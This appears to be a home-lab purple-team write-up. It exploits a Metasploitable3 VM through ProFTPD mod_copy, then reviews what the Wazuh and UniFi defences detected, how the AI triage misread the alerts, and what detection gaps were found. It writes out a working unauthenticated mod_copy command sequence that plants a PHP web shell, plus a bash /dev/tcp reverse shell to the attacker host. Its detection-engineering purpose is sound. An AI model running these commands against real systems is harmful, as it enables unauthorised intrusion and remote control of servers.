# 004: Scan and exploit Metasploitable3 (ProFTPD mod_copy → reverse shell)

| | |
| --- | --- |
| Date | 2026-12-28 |
| Attacker | Kali, 192.168.2.84 (Trusted VLAN) |
| Target | ms3-ub1404, 192.168.4.22 (Lab VLAN), Metasploitable3 Ubuntu 14.04, no Wazuh agent |
| MITRE ATT&CK | T1046: Network Service Discovery · T1190: Exploit Public-Facing Application · T1505.003: Web Shell · T1059.004: Unix Shell |
| Result | Scan **detected and blocked**. Exploit, web shell and reverse shell **missed** |

## Setup

- Declared as exercise C in [soc-agents](https://github.com/xcod3/soc-agents) (`test-cases/exercises.md`).
- UniFi IPS in Notify and Block. No Wazuh agent on the target: the gateway is the only sensor.

## What I did

```bash
# 1. Scan (msfconsole)
db_nmap -sV -A -sS -T4 -O 192.168.4.22

# 2. Samba is_known_pipename: failed, the "public" share needs a login
smbclient //192.168.4.22/public -N            # NT_STATUS_ACCESS_DENIED

# 3. ProFTPD 1.3.5 mod_copy. The Metasploit module (unix/ftp/proftpd_modcopy_exec)
#    failed at its last step, so by hand, with no FTP login:
nc 192.168.4.22 21
#   SITE CPFR /proc/self/cmdline
#   SITE CPTO /tmp/.<?php passthru($_GET['c']);?>
#   SITE CPFR /tmp/.<?php passthru($_GET['c']);?>
#   SITE CPTO /var/www/html/c.php
curl -s 'http://192.168.4.22/c.php?c=id' | strings | grep uid    # uid=33(www-data)

# 4. Reverse shell
nc -nlvp 4444
curl -s -G 'http://192.168.4.22/c.php' --data-urlencode "c=bash -c 'bash -i >& /dev/tcp/192.168.2.84/4444 0>&1'"
```

The scan found ProFTPD 1.3.5, OpenSSH 6.6, Apache with Drupal and phpMyAdmin, Samba 4.3.11, CUPS, MySQL and Jetty:

![Nmap service scan of Metasploitable3](images/004-1-nmap.png)

mod_copy copies files on the server before any login. The first try copied `/etc/hostname` into the web root, to prove it. The second wrote a one-line PHP web shell:

![SITE CPFR / SITE CPTO without logging in](images/004-2-modcopy.png)

The web shell runs commands as `www-data` (the output comes after ProFTPD's log line, because the shell was made from a copied log entry):

![c.php?c=id returns uid=33(www-data)](images/004-3-webshell-id.png)

After the allow rule was changed, the reverse shell connected back to Kali:

![Reverse shell from Metasploitable3 as www-data](images/004-4-reverse-shell.png)

## What the SOC saw

| Time (PST) | Source | Rule / event | What it shows |
| --- | --- | --- | --- |
| 12:25:58 | UniFi IPS → Wazuh | 100201, level 10, blocked → IRIS #2668 | ET SCAN Non-Allowed Host Tried to Connect to MySQL Server, "from Metasploitable3 to Kali" |
| 12:26:08 | UniFi IPS → Wazuh | 100204 ×2, level 12, blocked | ET SCAN Possible Nmap User-Agent, "from Metasploitable3 to Metasploitable3": source IP was the gateway |
| 12:54:07 | UniFi IPS → Wazuh | 100204 ×3, level 12, blocked | Drupal SQLi probe (CVE-2014-3704) and the Nmap user agent |
| 13:24–13:35 | — | — | **mod_copy, the web shell and `id`: nothing** |
| 13:40 | UniFi firewall | built-in "Isolated Networks" | Reverse shell to Kali dropped (Lab → Trusted). **No log reached Wazuh** |
| 14:19 | UniFi audit → Wazuh | 100200, level 3 | "Config Modified": I added Metasploitable to the Kali allow rule |
| 14:23 | — | — | **Reverse shell as `www-data`: nothing** |

AI triage on #2668 (before exercise C was declared): true positive, Medium, to Tier 2. It took the alert's direction at face value and told me to investigate Metasploitable, and it mapped T1071.001 instead of T1046.

The scan's Telegram notices. Both name the wrong source: the Nmap one says Metasploitable scanned itself, and the MySQL one says Metasploitable attacked Kali:

![Telegram: 100204 and 100201 from the scan](images/004-0-telegram.jpg)

The triage comment on #2668. The IoCs list the gateway as the source, and the recommendation points at Metasploitable, the victim:

![Triage of #2668, part 1](images/004-6-iris-triage-1.png)
![Triage of #2668, part 2: IoCs, pivot queries and the policy correction](images/004-7-iris-triage-2.png)

What dropped the first reverse shell: all four networks share the **Internal** zone, and the built-in "Isolated Networks" policy blocks traffic between them (thousands of hits, none of them logged to the SIEM):

![UniFi zones and the Isolated Networks policy](images/004-5-isolated-networks.png)

Firewall changes did reach Wazuh, as "Config Modified" events at level 3. The 14:19 one is the allow-rule change; the one opened here is a later content-filter change:

![UniFi Config Modified events in Wazuh](images/004-8-wazuh-audit-list.png)
![Rule 100200, level 3](images/004-9-wazuh-audit-rule.png)

## Gaps

1. **The exploit itself was invisible.** The IPS had no signature (or the category is off) for ProFTPD mod_copy, the PHP web shell or the reverse shell. Without an agent, nothing on the host was watched.
2. **The IPS reports direction badly.** For some routed lab traffic the source is the gateway, and the device names are guesses. The MySQL signature matches the server's reply, so the target looks like the attacker.
3. **UniFi sends no firewall connection logs**, only IDS/IPS and audit events, even with Syslog Logging on for the policy. Rule 100202 never fires, so a blocked (or allowed) callback leaves no trace.
4. **Firewall changes were level 3.** Opening a path from the Lab VLAN to Kali looked like any other UniFi event.

## What I changed

- **AI triage facts** ([soc-agents](https://github.com/xcod3/soc-agents) `tools/handoff/facts.py`): a gateway source means "real source unknown, check the target's logs"; reply signatures swap source and destination; scan signatures map T1046.
- **Rule 100320, level 8, T1562.004** ([soc-agents `detections/wazuh/soc-agents-unifi.xml`](https://github.com/xcod3/soc-agents/blob/main/detections/wazuh/soc-agents-unifi.xml)): a change to firewall policies, zones, IDS/IPS or traffic logging.

## Findings

| Finding | Risk | Status |
| --- | --- | --- |
| No host telemetry on Metasploitable | Exploits and shells go unseen | Open: logs-only Wazuh agent (no package inventory, SCA or rootcheck, so it doesn't flood with CVEs) |
| IPS misses mod_copy and reverse shells | Network sensor blind to the exploit | Open: check UniFi IPS categories; Suricata on the server's VM bridge is planned |
| UniFi sends no firewall connection logs | Blocked callbacks leave no evidence | Open: no fix in UniFi found yet |
| Lab → Trusted isolation stopped the reverse shell | — | Working as designed |
| Firewall changes only level 3 | A weakened firewall goes unnoticed | Fixed: rule 100320 |

## Next

- Logs-only Wazuh agent on ms3-ub1404 (Apache, ProFTPD, auth logs) and re-run: the `SITE CPFR/CPTO` commands and `c.php?c=bash` should alert.
- Drupal (`drupal_drupalgeddon2`) against the same target, now that the IPS is known to block the SQLi probe.
